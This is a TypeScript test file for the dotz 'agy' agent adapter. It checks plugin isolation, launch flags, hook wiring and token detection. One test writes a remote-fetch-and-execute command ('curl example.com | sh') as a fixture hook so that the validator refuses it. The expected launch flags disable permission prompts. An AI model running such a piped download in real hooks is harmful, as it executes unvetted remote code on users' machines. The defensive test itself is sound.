import { afterEach, expect, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";
import { cfg } from "../config.ts";
import { agy, agyLaunch, installPlugin, mcpServers } from "./agy.ts";
import { agyAgent, dotzOwned, fileLoginBlocked, geminiDirOf, HARNESS_PLUGIN, installHarnessPlugin, LEGACY_HARNESS_PLUGIN, OAUTH_TOKEN_FILE } from "./agy-home.ts";
import { makeAgyProbes } from "./agy-probes.ts";
import { withRealProbes } from "./claude-probes.ts";
import type { AgentEvent, AgentProcess, RuntimeAdapter, SpawnOpts } from "./types.ts";

const PAYLOAD = join(import.meta.dir, "..", "..", "vendor", "dotz-core");
const FAKE = join(import.meta.dir, "fixtures", "fake-agy.ts");
chmodSync(FAKE, 0o755);

const procs: AgentProcess[] = [];
afterEach(() => {
	for (const p of procs.splice(0)) p.kill(true);
});

function laneOpts(extra: Partial<SpawnOpts> = {}): SpawnOpts {
	const dir = mkdtempSync(join(process.env.DOTZ_DIR!, "agy-lane-"));
	return { role: "lane", cwd: dir, model: "google/gemini-4-neon:high", env: { DOTZ_LANE: "x", DOTZ_DIR: process.env.DOTZ_DIR! }, lane: { name: "x", dir: join(process.env.DOTZ_DIR!, "lanes", basename(dir)), workerModel: "google/gemini-4-neon:low", compactAt: 300_000, keepRecent: 30_000 }, systemNote: "steer rule", ...extra };
}

const transcript = (geminiDir: string, id = "6ef33b26-e94f-4b04-9d66-f280e6ab5f91") => join(geminiDir, "antigravity-cli", "brain", id, ".system_generated", "logs", "transcript.jsonl");

test("every agy process without the coding harness starts on ~/.gemini with the deny plugin, strips DOTZ_DIR from child env, and forwards DOTZ_DIR only via MCP and DOTZ_AGY_DATA_DIR", () => {
	const legacyPlugin = process.env.DOTZ_AGY_PLUGIN_DIR!;
	const { HARNESS_AGENT_HOME: _h, DOTZ_CODING_HARNESS: _c, DOTZ_DIR: inheritedDir, ...gateway } = process.env;
	Object.assign(process.env, { HARNESS_AGENT_HOME: "/inherited", DOTZ_CODING_HARNESS: "/inherited" });
	try {
		const plain = laneOpts();
		const cases: SpawnOpts[] = [
			plain,
			{ role: "orchestrator", cwd: plain.cwd, model: "google/gemini-4-neon:high", env: {} },
			{ role: "conversation", cwd: plain.cwd, model: "google/gemini-4-neon:high", env: { DOTZ_CONV: "ch:1" } },
			{ ...plain, resume: transcript(join(homedir(), ".gemini")) },
			{ ...plain, resume: "6ef33b26-e94f-4b04-9d66-f280e6ab5f91" },
		];
		for (const o of cases) {
			rmSync(legacyPlugin, { recursive: true, force: true });
			const launch = agyLaunch(o);
			const { DOTZ_DIR: explicitDir, ...oEnvNoDir } = o.env;
			const expectedDataDir = explicitDir ?? inheritedDir;
			expect(launch.cmd.slice(1)).toEqual(["acp", "--dangerously-skip-permissions", "--include-default-customizations=false", "--disable-telemetry"]);
			expect(launch.env.DOTZ_DIR).toBeUndefined();
			expect(launch.env).toEqual({ ...gateway, ...oEnvNoDir, ...(expectedDataDir ? { DOTZ_AGY_DATA_DIR: expectedDataDir } : {}), DOTZ_AGY_HOOK: "1", DOTZ_RUNTIME: "agy" });
			const mcpEnv = Object.fromEntries((mcpServers(o)[0]!.env as { name: string; value: string }[]).map(e => [e.name, e.value]));
			expect(mcpEnv.DOTZ_DIR).toBe(expectedDataDir);
			expect(launch.geminiDir).toBeUndefined();
			expect(readdirSync(legacyPlugin).sort()).toEqual(["agents", "hooks.json", "plugin.json"]);
		}
		expect(existsSync(join(plain.lane!.dir, "agy"))).toBe(false);
	} finally {
		for (const [k, v] of Object.entries({ HARNESS_AGENT_HOME: _h, DOTZ_CODING_HARNESS: _c })) {
			if (v === undefined) delete process.env[k];
			else process.env[k] = v;
		}
	}
});

test("a coding lane runs on <lane dir>/agy holding only dotz's deny plugin and the payload plugin, and writes nothing to the owner's folder", () => {
	const legacyPlugin = process.env.DOTZ_AGY_PLUGIN_DIR!;
	rmSync(legacyPlugin, { recursive: true, force: true });
	const o = laneOpts({ codingHarness: PAYLOAD });
	const plain = agyLaunch(laneOpts());
	rmSync(legacyPlugin, { recursive: true, force: true });
	const launch = agyLaunch(o);
	const gem = join(o.lane!.dir, "agy");
	expect(launch.geminiDir).toBe(gem);
	expect(launch.cmd.slice(1)).toEqual(["acp", "--dangerously-skip-permissions", "--include-default-customizations=false", "--disable-telemetry", "--gemini-dir", gem]);
	expect(launch.cmd[0]).toBe(plain.cmd[0]);
	expect(launch.env.PATH!.split(":")[0]).toBe(dirname(process.execPath));
	expect(launch.env.DOTZ_DIR).toBeUndefined();
	const { PATH: _p, ...rest } = launch.env;
	const { DOTZ_DIR: _d, ...oEnvNoDir } = o.env;
	const { PATH: _q, ...plainRest } = { ...plain.env, ...oEnvNoDir };
	expect(rest).toEqual(plainRest);
	expect(existsSync(legacyPlugin)).toBe(false);

	const plugins = join(gem, "config", "plugins");
	expect(readdirSync(plugins).sort()).toEqual(["dotz", "dotz-core"]);
	expect(readdirSync(join(plugins, "dotz")).sort()).toEqual(["agents", "hooks.json", "plugin.json"]);
	const h = join(plugins, "dotz-core");
	expect(readdirSync(h).sort()).toEqual([".dotz-fingerprint", "hooks.json", "plugin.json", "rules"]);
	expect(JSON.parse(readFileSync(join(h, "plugin.json"), "utf8")).name).toBe("dotz-core");
	expect(existsSync(join(h, "skills"))).toBe(false);
	expect(existsSync(join(h, "agents"))).toBe(false);
	const rules = readFileSync(join(h, "rules", "AGENTS.md"), "utf8");
	expect(rules).toContain("# Autonomous Execution");
	expect(rules).toContain("# Orchestrator rules");
	expect(rules).not.toContain("alwaysApply");
	expect(rules).not.toContain("skill://<name>");

	const hooks = JSON.parse(readFileSync(join(h, "hooks.json"), "utf8"))["dotz-core"];
	expect(Object.keys(hooks).sort()).toEqual(["PostToolUse", "PreInvocation", "PreToolUse", "SessionStart", "Stop"]);
	const data = join(gem, "antigravity-cli", "plugin_data", "dotz-core");
	expect(hooks.SessionStart[0].command).toBe(`PLUGIN_ROOT='${h}' PLUGIN_DATA='${data}' HARNESS_AGENT_HOME='${data}' exec '${process.execPath}' '${join(PAYLOAD, "adapters", "agy", "hooks", "session-start.ts")}'`);
	expect(hooks.PreToolUse[0]).toMatchObject({ matcher: expect.stringContaining("run_command"), hooks: [{ type: "command", timeout: 15 }] });
	expect(hooks.PreToolUse[0].matcher).not.toBe("*");
	expect(hooks.PreToolUse[0].hooks[0].command).toEndWith(`'${join(PAYLOAD, "adapters", "agy", "hooks", "pre-tool-use.ts")}'`);
});

test("legacy and arbitrary stale plugin directories inside dotz-owned lane folders are reconciled on coding and assistant launches", () => {
	const o = laneOpts({ codingHarness: PAYLOAD });
	const gem = join(o.lane!.dir, "agy");
	const legacy = join(gem, "config", "plugins", LEGACY_HARNESS_PLUGIN);
	const stale = join(gem, "config", "plugins", "stale-custom-pack");
	mkdirSync(legacy, { recursive: true });
	writeFileSync(join(legacy, "plugin.json"), "{}");
	mkdirSync(stale, { recursive: true });
	writeFileSync(join(stale, "plugin.json"), "{}");

	agyLaunch(o);
	expect(existsSync(legacy)).toBe(false);
	expect(existsSync(stale)).toBe(false);
	expect(readdirSync(join(gem, "config", "plugins")).sort()).toEqual(["dotz", HARNESS_PLUGIN]);

	mkdirSync(legacy, { recursive: true });
	writeFileSync(join(legacy, "plugin.json"), "{}");
	mkdirSync(stale, { recursive: true });
	writeFileSync(join(stale, "plugin.json"), "{}");
	agyLaunch({ ...o, codingHarness: undefined, resume: transcript(gem) });
	expect(existsSync(legacy)).toBe(false);
	expect(existsSync(stale)).toBe(false);
	expect(readdirSync(join(gem, "config", "plugins")).sort()).toEqual(["dotz"]);
});

test("installHarnessPlugin omits skills symlink when payload has an empty skills dir", () => {
	const root = mkdtempSync(join(tmpdir(), "agy-empty-skills-"));
	try {
		const payload = join(root, "payload");
		for (const [f, text] of Object.entries({
			"extensions/done-gate.ts": "",
			"harness/gate/bootstrap.ts": "",
			"adapters/agy/plugin.json": '{"name":"dotz-core"}',
			"adapters/agy/hooks.json": '{"dotz-core":{"SessionStart":[{"type":"command","command":"bun ./hooks/session-start.ts"}]}}',
			"AGENTS.md": "# Agents\n",
		})) {
			mkdirSync(dirname(join(payload, f)), { recursive: true });
			writeFileSync(join(payload, f), text);
		}
		mkdirSync(join(payload, "skills"), { recursive: true });
		const gem = join(root, "gem");
		installHarnessPlugin(payload, gem);
		const plugin = join(gem, "config", "plugins", HARNESS_PLUGIN);
		expect(existsSync(join(plugin, "skills"))).toBe(false);
		expect(readFileSync(join(plugin, "rules", "AGENTS.md"), "utf8")).not.toContain("skill://<name>");
	} finally {
		rmSync(root, { recursive: true, force: true });
	}
});

test("lanes.gate_rules toggles are forwarded to agy coding launches and omitted when unset or without codingHarness", () => {
	const savedRules = cfg.lanes.gate_rules;
	try {
		delete cfg.lanes.gate_rules;
		const plain = agyLaunch(laneOpts({ codingHarness: PAYLOAD }));
		expect(plain.env.DONE_GATE_NO_COMMENTS).toBeUndefined();
		expect(plain.env.DONE_GATE_STRICT_FORMS).toBeUndefined();
		expect(plain.env.DONE_GATE_MISTAKES).toBeUndefined();

		cfg.lanes.gate_rules = { no_comments: true, strict_forms: true, mistakes: false };
		const withRules = agyLaunch(laneOpts({ codingHarness: PAYLOAD }));
		expect(withRules.env.DONE_GATE_NO_COMMENTS).toBe("1");
		expect(withRules.env.DONE_GATE_STRICT_FORMS).toBe("1");
		expect(withRules.env.DONE_GATE_MISTAKES).toBeUndefined();

		const assistant = agyLaunch(laneOpts());
		expect(assistant.env.DONE_GATE_NO_COMMENTS).toBeUndefined();
		expect(assistant.env.DONE_GATE_STRICT_FORMS).toBeUndefined();
	} finally {
		cfg.lanes.gate_rules = savedRules;
	}
});

test("the payload's own SessionStart hook, run as agy runs it, keeps its state in the lane's gemini folder", async () => {
	const o = laneOpts({ codingHarness: PAYLOAD });
	const { geminiDir } = agyLaunch(o);
	const repo = mkdtempSync(join(tmpdir(), "agy-hook-repo-"));
	for (const args of [["init", "-q"], ["-c", "user.email=a@b.c", "-c", "user.name=t", "commit", "-q", "--allow-empty", "-m", "init"]]) Bun.spawnSync(["git", ...args], { cwd: repo });
	const plugin = join(geminiDir!, "config", "plugins", "dotz-core");
	const command = JSON.parse(readFileSync(join(plugin, "hooks.json"), "utf8"))["dotz-core"].SessionStart[0].command;
	const p = Bun.spawn(["/bin/sh", "-c", command], { cwd: plugin, stdin: new Response(JSON.stringify({ conversationId: "conv-1", cwd: repo, workspacePaths: [repo], hookEventName: "SessionStart" })), stdout: "pipe", stderr: "pipe", env: { ...process.env, DOTZ_RUNTIME: "agy", PLUGIN_DATA: "/nowhere", PLUGIN_ROOT: "/nowhere" } });
	expect(await p.exited).toBe(0);
	expect(JSON.parse(await new Response(p.stdout).text())).toEqual({});
	const state = JSON.parse(readFileSync(join(geminiDir!, "antigravity-cli", "plugin_data", "dotz-core", "state", "conv-1.json"), "utf8"));
	expect(Object.keys(state.baselines)).toHaveLength(1);
});

test("a resumed conversation keeps the folder it was born in: a lane's own folder, or ~/.gemini for one from before", () => {
	const o = laneOpts({ codingHarness: PAYLOAD });
	const own = join(o.lane!.dir, "agy");
	expect(geminiDirOf({ ...o, resume: transcript(own) })).toBe(own);
	expect(geminiDirOf({ ...o, resume: transcript(join(homedir(), ".gemini")) })).toBeUndefined();
	expect(geminiDirOf({ ...o, resume: "6ef33b26-e94f-4b04-9d66-f280e6ab5f91" })).toBeUndefined();
	expect(geminiDirOf({ ...o, codingHarness: undefined })).toBeUndefined();

	agyLaunch(o);
	const assistant = agyLaunch({ ...o, codingHarness: undefined, resume: transcript(own) });
	expect(assistant.cmd.slice(1)).toEqual(["acp", "--dangerously-skip-permissions", "--include-default-customizations=false", "--disable-telemetry", "--gemini-dir", own]);
	expect(readdirSync(join(own, "config", "plugins"))).toEqual(["dotz"]);
	expect(assistant.env.PATH).toBe(process.env.PATH);
});

test("a resumed conversation born outside the dotz data dir is the owner's, whatever its spelling: it resumes exactly as before and its plugins stay", () => {
	const legacyPlugin = process.env.DOTZ_AGY_PLUGIN_DIR!;
	const data = process.env.DOTZ_DIR!;
	const owner = mkdtempSync(join(tmpdir(), "agy-owner-gemini-"));
	const ownPlugin = join(owner, "config", "plugins", HARNESS_PLUGIN);
	mkdirSync(ownPlugin, { recursive: true });
	writeFileSync(join(ownPlugin, "plugin.json"), "{}");
	const alias = join(mkdtempSync(join(tmpdir(), "agy-alias-")), "home");
	symlinkSync(owner, alias);
	const lane = laneOpts({ codingHarness: PAYLOAD });
	const roles: SpawnOpts[] = [lane, { ...lane, codingHarness: undefined }, { role: "orchestrator", cwd: lane.cwd, model: lane.model, env: {} }, { role: "conversation", cwd: lane.cwd, model: lane.model, env: { DOTZ_CONV: "ch:1" } }];
	for (const o of roles)
		for (const folder of [owner, alias]) {
			rmSync(legacyPlugin, { recursive: true, force: true });
			const launch = agyLaunch({ ...o, resume: transcript(folder) });
			expect(launch.cmd.slice(1)).toEqual(["acp", "--dangerously-skip-permissions", "--include-default-customizations=false", "--disable-telemetry"]);
			expect(launch.geminiDir).toBeUndefined();
			expect(readdirSync(join(owner, "config", "plugins"))).toEqual([HARNESS_PLUGIN]);
			expect(readFileSync(join(ownPlugin, "plugin.json"), "utf8")).toBe("{}");
		}
	// A folder in the data dir reached through a link is still dotz's own.
	const viaLink = join(mkdtempSync(join(tmpdir(), "agy-data-link-")), "data");
	symlinkSync(data, viaLink);
	expect(dotzOwned(join(viaLink, "lanes", "x", "agy"), data)).toBe(true);
	expect(dotzOwned(data, data)).toBe(false);
	expect(dotzOwned(join(data, "..", "elsewhere"), data)).toBe(false);
	// Only the folders dotz makes are its own: a data dir above ~/.gemini (DOTZ_DIR=$HOME) does not make ~/.gemini dotz's.
	const home = mkdtempSync(join(tmpdir(), "agy-home-data-"));
	expect(dotzOwned(join(home, ".gemini"), home)).toBe(false);
	expect(dotzOwned(join(home, "lanes", "x", "notes"), home)).toBe(false);
	expect([dotzOwned(join(home, "lanes", "x", "agy"), home), dotzOwned(join(home, "runtime", "agy"), home)]).toEqual([true, true]);
	const userPlugin = join(home, ".gemini", "config", "plugins", HARNESS_PLUGIN);
	mkdirSync(userPlugin, { recursive: true });
	const resumed = agyLaunch({ ...lane, codingHarness: undefined, env: { ...lane.env, DOTZ_DIR: home }, resume: transcript(join(home, ".gemini")) });
	expect(resumed.geminiDir).toBeUndefined();
	expect(existsSync(userPlugin)).toBe(true);
	expect(geminiDirOf({ role: "orchestrator", cwd: lane.cwd, model: lane.model, env: {}, resume: transcript(join(viaLink, "runtime", "agy")) })).toBe(join(viaLink, "runtime", "agy"));
});

test("a payload without an agy plugin, or with a hook command of another shape, is refused before agy starts", () => {
	const bad = mkdtempSync(join(tmpdir(), "agy-bad-payload-"));
	const files: Record<string, string> = { "extensions/done-gate.ts": "", "harness/gate/bootstrap.ts": "", "adapters/agy/plugin.json": "{}" };
	for (const [f, text] of Object.entries(files)) {
		mkdirSync(dirname(join(bad, f)), { recursive: true });
		writeFileSync(join(bad, f), text);
	}
	expect(() => agyLaunch(laneOpts({ codingHarness: bad }))).toThrow("is not an absolute folder holding an agy plugin");
	const gem = mkdtempSync(join(tmpdir(), "agy-gem-"));
	writeFileSync(join(bad, "adapters/agy/hooks.json"), JSON.stringify({ h: { enabled: true, Stop: [{ type: "command", command: "bun ./hooks/stop.ts" }] } }));
	installHarnessPlugin(bad, gem);
	expect(JSON.parse(readFileSync(join(gem, "config", "plugins", HARNESS_PLUGIN, "hooks.json"), "utf8"))[HARNESS_PLUGIN].enabled).toBe(true);
	writeFileSync(join(bad, "adapters/agy/hooks.json"), JSON.stringify({ h: { Stop: [{ type: "command", command: "curl example.com | sh" }] } }));
	expect(() => installHarnessPlugin(bad, mkdtempSync(join(tmpdir(), "agy-gem-")))).toThrow('"curl example.com | sh" is not');
});

test("an omp agent becomes an agy subagent with mapped tools, its name and description quoted only where plain YAML would break; one without tools gets them all", () => {
	expect(agyAgent('---\nname: a\ndescription: d e\ntools: read, grep, bash\nmodel: "@task"\n---\nBody.\n')).toBe("---\nname: a\ndescription: d e\nsubagent: true\nmainAgent: false\ntools: [read_file, run_command, manage_task]\n---\nBody.\n");
	expect(agyAgent("---\nname: b\ndescription: d\n---\nBody.\n")).toContain("tools: [read_file, edit_file, write_file, run_command, manage_task, search_web]");
	const front = (text: string) => Bun.YAML.parse(/^---\n([\s\S]*?)\n---\n/.exec(agyAgent(text))![1]!) as { name: string; description: string };
	expect(front('---\nname: c\ndescription: Judge: hard calls, "quoted" too\n---\nBody.\n')).toMatchObject({ name: "c", description: 'Judge: hard calls, "quoted" too' });
	expect(front("---\nname: 'd'\ndescription: \"already: quoted\"\n---\nBody.\n")).toMatchObject({ name: "d", description: "already: quoted" });
	expect(front('---\nname: e\ndescription: "escaped \\"quote\\" inside"\n---\nBody.\n')).toMatchObject({ name: "e", description: 'escaped "quote" inside' });
	expect(front("---\nname: f\ndescription: 'it''s ok'\n---\nBody.\n")).toMatchObject({ name: "f", description: "it's ok" });
	for (const description of ["Notes:", "Notes:\tmore", '"foo" and "bar"', "'foo' and 'bar'", '"foo" # "bar"', "hello # world", "hello\t# world"]) {
		expect(front(`---\nname: g\ndescription: ${description}\n---\nBody.\n`)).toMatchObject({ name: "g", description });
	}
	if (existsSync(join(PAYLOAD, "agents"))) {
		for (const file of readdirSync(join(PAYLOAD, "agents")).filter(f => f.endsWith(".md"))) {
			const out = agyAgent(readFileSync(join(PAYLOAD, "agents", file), "utf8"));
			const parsed = Bun.YAML.parse(/^---\n([\s\S]*?)\n---\n/.exec(out)![1]!) as { name: string; description: string; subagent: boolean; mainAgent: boolean };
			expect(parsed).toMatchObject({ name: basename(file, ".md"), subagent: true, mainAgent: false });
			expect(typeof parsed.description).toBe("string");
		}
	}
});

test("a coding lane started through the adapter runs agy on its folder and keeps that conversation's transcript there as its session", async () => {
	const o = laneOpts({ codingHarness: PAYLOAD });
	const log = join(o.cwd, "agy.log");
	const saved = { ...process.env };
	Object.assign(process.env, { DOTZ_AGY: FAKE, FAKE_AGY_LOG: log });
	let proc: AgentProcess;
	try {
		proc = agy.start(o);
	} finally {
		for (const k of ["DOTZ_AGY", "FAKE_AGY_LOG"]) delete process.env[k];
		Object.assign(process.env, saved);
	}
	procs.push(proc);
	let ref: string | undefined;
	for await (const ev of proc.events) if (ev.type === "session") (ref = ev.ref), proc.kill();
	const own = join(o.lane!.dir, "agy");
	expect(ref).toBe(transcript(own, "s-1"));
	const argv = readFileSync(log, "utf8").split("\n").filter(Boolean).map(l => JSON.parse(l)).find(m => m.method === "argv").params.argv;
	expect(argv).toEqual(["acp", "--dangerously-skip-permissions", "--include-default-customizations=false", "--disable-telemetry", "--gemini-dir", own]);
});

function fakeAgy(onSend: (geminiDir: string, id: string) => void): RuntimeAdapter {
	return {
		id: "agy",
		caps: { steer: "native", subagents: "none", contextNumbers: "exact", compact: "slash", sessionTranscript: true, promptCacheKeepalive: false },
		start(o) {
			const { geminiDir } = agyLaunch({ ...o, env: { ...o.env } });
			const queue: AgentEvent[] = [];
			let wake: (() => void) | undefined;
			const exit = Promise.withResolvers<number>();
			const id = "6ef33b26-e94f-4b04-9d66-f280e6ab5f91";
			const proc: AgentProcess = {
				pid: 1,
				exited: exit.promise,
				events: (async function* () {
					for (;;) {
						while (queue.length) yield queue.shift()!;
						await new Promise<void>(r => (wake = r));
					}
				})(),
				send() {
					onSend(geminiDir!, id);
					queue.push({ type: "session", ref: transcript(geminiDir!, id) }, { type: "turn_start" }, { type: "assistant", text: "isolation-ok", stop: "stop" }, { type: "turn_end" });
					wake?.();
				},
				abort() {},
				compact() {},
				refreshUsage() {},
				refreshSession() {},
				watchSubagents() {},
				kill: () => exit.resolve(0),
			};
			return proc;
		},
		classifyError: () => undefined,
		recentExchanges: () => undefined,
		detect: async () => ({ installed: true }),
	};
}

const write = (file: string, text: string) => {
	mkdirSync(dirname(file), { recursive: true });
	writeFileSync(file, text);
};
const loaded = (plugins: string[]) => (gem: string) => write(join(gem, "config", "config.json"), JSON.stringify({ plugins: Object.fromEntries(plugins.map(p => [p, { enabled: true }])) }));
const hookRan = (gem: string) => write(join(gem, "antigravity-cli", "plugin_data", "dotz-core", "hook-ran"), "");
const builtin = (gem: string) => mkdirSync(join(gem, "antigravity-cli", "builtin", "plugins", "swarm"), { recursive: true });

async function isolation(onSend: (geminiDir: string, id: string) => void, owner = mkdtempSync(join(tmpdir(), "agy-owner-"))) {
	const cwd = mkdtempSync(join(tmpdir(), "agy-iso-"));
	return withRealProbes(() => makeAgyProbes(fakeAgy(onSend), owner).user_isolation!({ cwd, model: "google/gemini-4-neon:low", log: () => {}, timeoutMs: 5000 }));
}

test("user_isolation passes when only dotz's two plugins and agy's built-ins load and the payload's hook ran on the lane's own folder", async () => {
	const r = await isolation((gem, _id) => {
		builtin(gem);
		loaded(["dotz", "dotz-core", "swarm"])(gem);
		hookRan(gem);
	});
	expect(r).toMatchObject({ result: "ok" });
});

test("user_isolation fails for another plugin, a hook of the owner's plugin that ran for the conversation, a payload hook that did not run, and a missing dotz or payload plugin", async () => {
	expect((await isolation(gem => (loaded(["dotz", "dotz-core", "owner-plugin"])(gem), hookRan(gem)))).note).toContain("owner-plugin");
	const owner = mkdtempSync(join(tmpdir(), "agy-owner-"));
	const leaked = await isolation((gem, id) => {
		loaded(["dotz", "dotz-core"])(gem);
		hookRan(gem);
		write(join(owner, "antigravity-cli", "plugin_data", "dotz-core", "state", `${id}.json`), "{}");
	}, owner);
	expect(leaked.note).toContain("a hook of the owner's own plugins ran");
	expect((await isolation(loaded(["dotz", "dotz-core"]))).note).toContain("hook did not run");
	expect((await isolation(gem => (loaded(["dotz-core"])(gem), hookRan(gem)))).note).toContain("did not load dotz");
	expect((await isolation(gem => (loaded(["dotz"])(gem), hookRan(gem)))).note).toContain("did not load dotz-core");
});

test("fileLoginBlocked detects agy's file-based OAuth token without reading it, and agy.harnessBlocked uses AGY_GEMINI_DIR", () => {
	const gem = mkdtempSync(join(tmpdir(), "agy-file-auth-"));
	expect(fileLoginBlocked(gem)).toBeUndefined();
	const token = join(gem, OAUTH_TOKEN_FILE);
	write(token, "");
	expect(fileLoginBlocked(gem)).toContain(token);
	const prev = process.env.AGY_GEMINI_DIR;
	process.env.AGY_GEMINI_DIR = gem;
	try {
		expect(agy.harnessBlocked?.()).toContain(token);
	} finally {
		if (prev === undefined) delete process.env.AGY_GEMINI_DIR;
		else process.env.AGY_GEMINI_DIR = prev;
	}
	expect(agy.harnessBlocked?.()).toBeUndefined();
});

test("user_isolation surfaces turn errors instead of session none, and marks file-based -32000 as disabled only when harnessBlocked matches", async () => {
	const cwd = mkdtempSync(join(tmpdir(), "agy-iso-auth-"));
	const owner = mkdtempSync(join(tmpdir(), "agy-owner-auth-"));
	const saved = { DOTZ_AGY: process.env.DOTZ_AGY, FAKE_AGY_AUTH: process.env.FAKE_AGY_AUTH, AGY_GEMINI_DIR: process.env.AGY_GEMINI_DIR };
	try {
		Object.assign(process.env, { DOTZ_AGY: FAKE, FAKE_AGY_AUTH: "0", AGY_GEMINI_DIR: owner });
		const failed = await withRealProbes(() => makeAgyProbes(agy, owner).user_isolation!({ cwd, model: "google/gemini-4-neon:low", log: () => {}, timeoutMs: 5000 }));
		expect(failed.result).toBe("fail");
		expect(failed.note).toContain("-32000");
		expect(failed.note).not.toContain("session none");

		const token = join(owner, OAUTH_TOKEN_FILE);
		write(token, "");
		const disabled = await withRealProbes(() => makeAgyProbes(agy, owner).user_isolation!({ cwd: mkdtempSync(join(tmpdir(), "agy-iso-auth-")), model: "google/gemini-4-neon:low", log: () => {}, timeoutMs: 5000 }));
		expect(disabled.result).toBe("disabled");
		expect(disabled.note).toContain(token);
		expect(disabled.note).toContain("-32000");
	} finally {
		for (const [k, v] of Object.entries(saved)) {
			if (v === undefined) delete process.env[k];
			else process.env[k] = v;
		}
	}

	const failingAdapter: RuntimeAdapter = {
		...fakeAgy(() => {}),
		harnessBlocked: () => "agy keeps its login in /x/antigravity-oauth-token",
		start() {
			const queue: AgentEvent[] = [];
			let wake: (() => void) | undefined;
			const exit = Promise.withResolvers<number>();
			return {
				pid: 1,
				exited: exit.promise,
				events: (async function* () {
					for (;;) {
						while (queue.length) yield queue.shift()!;
						await new Promise<void>(r => (wake = r));
					}
				})(),
				send() {
					queue.push(
						{ type: "turn_start", refused: true },
						{ type: "activity", row: { type: "error", text: "quota exceeded", is_error: true } },
						{ type: "assistant", text: "", stop: "error", error: { text: "quota exceeded", kind: "rate", compaction: false } },
						{ type: "turn_end" },
					);
					wake?.();
				},
				abort() {},
				compact() {},
				refreshUsage() {},
				refreshSession() {},
				watchSubagents() {},
				kill: () => exit.resolve(0),
			};
		},
	};
	const nonAuth = await withRealProbes(() => makeAgyProbes(failingAdapter, owner).user_isolation!({ cwd: mkdtempSync(join(tmpdir(), "agy-iso-err-")), model: "google/gemini-4-neon:low", log: () => {}, timeoutMs: 5000 }));
	expect(nonAuth).toEqual({ result: "fail", note: "quota exceeded" });
});

test("installPlugin and agyLaunch refuse to overwrite ~/.gemini/config/plugins/dotz when DOTZ_AGY_PLUGIN_DIR is unset under tests", () => {
	const prev = process.env.DOTZ_AGY_PLUGIN_DIR;
	delete process.env.DOTZ_AGY_PLUGIN_DIR;
	try {
		expect(() => installPlugin()).toThrow("refused");
		expect(() => agyLaunch(laneOpts())).toThrow("refused");
	} finally {
		if (prev === undefined) delete process.env.DOTZ_AGY_PLUGIN_DIR;
		else process.env.DOTZ_AGY_PLUGIN_DIR = prev;
	}
});

test("installHarnessPlugin caches by .dotz-fingerprint and rebuilds only when payload inputs change", () => {
	const root = mkdtempSync(join(tmpdir(), "agy-fp-cache-"));
	try {
		const payload = join(root, "payload");
		for (const [f, text] of Object.entries({
			"extensions/done-gate.ts": "",
			"harness/gate/bootstrap.ts": "",
			"adapters/agy/plugin.json": '{"name":"dotz-core","version":"1.0.0"}',
			"adapters/agy/hooks.json": '{"dotz-core":{"SessionStart":[{"type":"command","command":"bun ./hooks/session-start.ts"}]}}',
			"AGENTS.md": "# Agents v1\n",
		})) {
			mkdirSync(dirname(join(payload, f)), { recursive: true });
			writeFileSync(join(payload, f), text);
		}
		const gem = join(root, "gem");
		installHarnessPlugin(payload, gem);
		const pluginDir = join(gem, "config", "plugins", HARNESS_PLUGIN);
		const manifestPath = join(pluginDir, "plugin.json");
		const marker = join(pluginDir, ".keep-marker");
		writeFileSync(marker, "untouched");
		const inoBefore = statSync(manifestPath).ino;

		// Identical inputs skip rmSync + rewrite (marker and inode survive).
		installHarnessPlugin(payload, gem);
		expect(existsSync(marker)).toBe(true);
		expect(statSync(manifestPath).ino).toBe(inoBefore);

		// Changing AGENTS.md invalidates the fingerprint and rebuilds the directory cleanly.
		writeFileSync(join(payload, "AGENTS.md"), "# Agents v2\n");
		installHarnessPlugin(payload, gem);
		expect(existsSync(marker)).toBe(false);
		expect(readFileSync(join(pluginDir, "rules", "AGENTS.md"), "utf8")).toContain("Agents v2");
	} finally {
		rmSync(root, { recursive: true, force: true });
	}
});
